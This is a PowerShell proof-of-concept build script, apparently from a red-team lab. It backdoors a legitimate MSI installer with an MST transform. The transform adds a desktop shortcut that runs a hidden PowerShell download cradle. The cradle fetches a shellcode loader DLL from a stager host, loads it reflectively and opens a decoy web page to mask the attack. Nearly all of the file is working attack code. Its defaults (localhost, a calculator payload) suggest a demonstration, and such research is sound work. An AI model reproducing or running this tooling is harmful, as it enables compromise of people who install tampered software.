param(
    [string]$Shellcode,
    [string]$TargetMsi,
    [string]$ShortcutName = "Report-2027",
    [ValidateSet("auto","x64","x86")]
    [string]$Arch = "auto",
    [string]$StagerHost = "127.0.0.1",
    [int]$StagerPort = 8000
)

$ErrorActionPreference = "Stop"

# Auto-detect arch from shellcode filename
if ($Arch -eq "auto") {
    if ($Shellcode -and (Split-Path $Shellcode -Leaf) -match '86') { $Arch = "x86" }
    else { $Arch = "x64" }
}
$baseDir = Split-Path -Parent (Split-Path -Parent (Split-Path -Parent $PSScriptRoot))
$pocDir = $PSScriptRoot
$buildDir = Join-Path $pocDir "build"

if (-not (Test-Path $buildDir)) { New-Item -ItemType Directory -Path $buildDir | Out-Null }

if (-not $Shellcode) {
    if ($Arch -eq "x64") { $Shellcode = Join-Path $baseDir "shellcode\calc64.bin" }
    else { $Shellcode = Join-Path $baseDir "shellcode\calc86.bin" }
}

if (-not [System.IO.Path]::IsPathRooted($Shellcode)) {
    $candidates = @(
        (Join-Path $baseDir $Shellcode),
        (Join-Path $pocDir $Shellcode)
    )
    $resolved = $candidates | Where-Object { Test-Path $_ } | Select-Object -First 1
    if ($resolved) { $Shellcode = $resolved }
}

if (-not (Test-Path $Shellcode)) {
    Write-Error "Shellcode file not found: $Shellcode"
    exit 1
}

if (-not $TargetMsi) {
    $TargetMsi = Join-Path $baseDir "target\putty-0.67-installer.msi"
}

if (-not (Test-Path $TargetMsi)) {
    Write-Error "Target MSI not found: $TargetMsi - Run install.ps1 or target\download.ps1 first to download target MSI installers."
    exit 1
}

Write-Host "`n[+] Shellcode      : $Shellcode" -ForegroundColor Cyan
Write-Host "[+] Arch           : $Arch" -ForegroundColor Cyan
Write-Host "[+] Target MSI     : $TargetMsi" -ForegroundColor Cyan
Write-Host "[+] Shortcut name  : $ShortcutName" -ForegroundColor Cyan
Write-Host "[+] Stager URL     : http://${StagerHost}:${StagerPort}/loader.dll" -ForegroundColor Cyan

$loader    = Join-Path $baseDir "loader\generateLoader.py"
$snatcher  = Join-Path $baseDir "tools\MSISnatcher\msisnatcher.py"
$torch     = Join-Path $baseDir "tools\wix\torch.exe"
$universal = Join-Path $baseDir "tools\universal-mst\makeItUniversal.py"
$python    = "uv"

$originalMsi   = Join-Path $buildDir "original.msi"
$backdooredMsi = Join-Path $buildDir "backdoored.msi"
$mstOut        = Join-Path $buildDir "transform.mst"
$wwwDir        = Join-Path $pocDir "www"
$wwwDll        = Join-Path $wwwDir "loader.dll"

# Step 1: Build .NET DLL shellcode loader for HTTP hosting
Write-Host "`n[+] Step 1: Building .NET DLL shellcode loader..." -ForegroundColor Green
if (-not (Test-Path $wwwDir)) { New-Item -ItemType Directory -Path $wwwDir | Out-Null }
& $python run --project (Split-Path $loader) $loader $Shellcode -o $wwwDll -c $Arch -dv v4 -t createthread

# Step 2: Build LNK arguments (PowerShell download cradle)
$stagerCmd = "`$d=(New-Object Net.WebClient).DownloadData('http://${StagerHost}:${StagerPort}/loader.dll');[\[]Reflection.Assembly]::Load(`$d);[\[]CustomActions.CustomAction]::Execute()"
$decoyUrl = "https://www.gartner.com/en/articles/top-technology-trends-2027"
$lnkArgs = "/c start /min powershell.exe -ep bypass -w hidden -c `"$stagerCmd`" & explorer `"$decoyUrl`""

# Step 3: Copy target MSI
Write-Host "`n[+] Step 2: Copying target MSI..." -ForegroundColor Green
Copy-Item $TargetMsi $originalMsi -Force

# Step 4: Backdoor with msisnatcher shortcut mode (cmd.exe with cradle as args)
Write-Host "`n[+] Step 3: Backdooring MSI with 'shortcut' attack..." -ForegroundColor Green
& $python run --project (Split-Path $snatcher) $snatcher -i $originalMsi shortcut $backdooredMsi -1 "[SystemFolder]cmd.exe" -2 $ShortcutName -3 "%%PLACEHOLDER%%"
if (-not (Test-Path $backdooredMsi)) {
    Write-Error "msisnatcher failed."
    exit 1
}

# Patch the placeholder with the real cradle via MSI API (avoids CLI quoting issues)
$patchScript = @"
import ctypes, ctypes.wintypes as w, sys
msi = ctypes.windll.msi
ERROR_SUCCESS = 0
h = w.HANDLE()
r = msi.MsiOpenDatabaseW(sys.argv[1], 1, ctypes.byref(h))
if r != ERROR_SUCCESS: sys.exit(f'MsiOpenDatabase: {r}')
view = w.HANDLE()
r = msi.MsiDatabaseOpenViewW(h, "UPDATE Shortcut SET Arguments = ? WHERE Arguments = '%%PLACEHOLDER%%'", ctypes.byref(view))
if r != ERROR_SUCCESS: sys.exit(f'OpenView: {r}')
rec = msi.MsiCreateRecord(1)
msi.MsiRecordSetStringW(rec, 1, sys.argv[2])
msi.MsiViewExecute(view, rec)
msi.MsiViewClose(view)
msi.MsiCloseHandle(view)
msi.MsiCloseHandle(rec)
msi.MsiDatabaseCommit(h)
msi.MsiCloseHandle(h)
print('[+] Patched Shortcut Arguments in MSI.')
"@
$patchFile = Join-Path $buildDir "_patch_args.py"
Set-Content -Path $patchFile -Value $patchScript -Encoding UTF8
& $python run --no-project --python 3.13 $patchFile $backdooredMsi $lnkArgs
Remove-Item $patchFile -Force -ErrorAction SilentlyContinue

# Step 5: Generate MST via native MSI API (torch misses Component table additions)
Write-Host "`n[+] Step 4: Generating MST transform..." -ForegroundColor Green
$genScript = @"
import ctypes, ctypes.wintypes as w, sys, os
msi = ctypes.windll.msi
ERROR_SUCCESS = 0
hModified = w.HANDLE()
hOriginal = w.HANDLE()
r = msi.MsiOpenDatabaseW(sys.argv[1], 0, ctypes.byref(hModified))
if r != ERROR_SUCCESS: sys.exit(f'Open modified: {r}')
r = msi.MsiOpenDatabaseW(sys.argv[2], 0, ctypes.byref(hOriginal))
if r != ERROR_SUCCESS: sys.exit(f'Open original: {r}')
out = sys.argv[3]
if os.path.exists(out): os.remove(out)
r = msi.MsiDatabaseGenerateTransformW(hModified, hOriginal, out, 0, 0)
if r != ERROR_SUCCESS: sys.exit(f'GenerateTransform: {r}')
r = msi.MsiCreateTransformSummaryInfoW(hModified, hOriginal, out, 0, 0)
if r != ERROR_SUCCESS: sys.exit(f'CreateTransformSummaryInfo: {r}')
msi.MsiCloseHandle(hOriginal)
msi.MsiCloseHandle(hModified)
print('[+] Transform generated via MSI API.')
"@
$genFile = Join-Path $buildDir "_gen_transform.py"
Set-Content -Path $genFile -Value $genScript -Encoding UTF8
& $python run --no-project --python 3.13 $genFile $backdooredMsi $originalMsi $mstOut
Remove-Item $genFile -Force -ErrorAction SilentlyContinue
if (-not (Test-Path $mstOut)) {
    Write-Error "Transform generation failed."
    exit 1
}

Remove-Item $backdooredMsi -Force -ErrorAction SilentlyContinue

# Step 6: Make MST universal
Write-Host "`n[+] Step 5: Patching MST to be universal..." -ForegroundColor Green
& $python run --project (Split-Path $universal) $universal $mstOut $mstOut

Write-Host "`n[+] Done!" -ForegroundColor Green
Write-Host "    Original MSI : $originalMsi" -ForegroundColor Yellow
Write-Host "    Transform    : $mstOut" -ForegroundColor Yellow
Write-Host ""
Write-Host "[*] DEMO STEPS:" -ForegroundColor Yellow
Write-Host "    1. Start web server:  cd $wwwDir && uv run --no-project -m http.server $StagerPort" -ForegroundColor Yellow
Write-Host "    2. Install MSI+MST:   run.bat  (drops $ShortcutName.lnk to Desktop)" -ForegroundColor Yellow
Write-Host "    3. Double-click $ShortcutName.lnk on Desktop -> shellcode + decoy URL" -ForegroundColor Yellow
Write-Host "    4. Cleanup:           cleanup.bat  (removes LNK and uninstalls)" -ForegroundColor Yellow
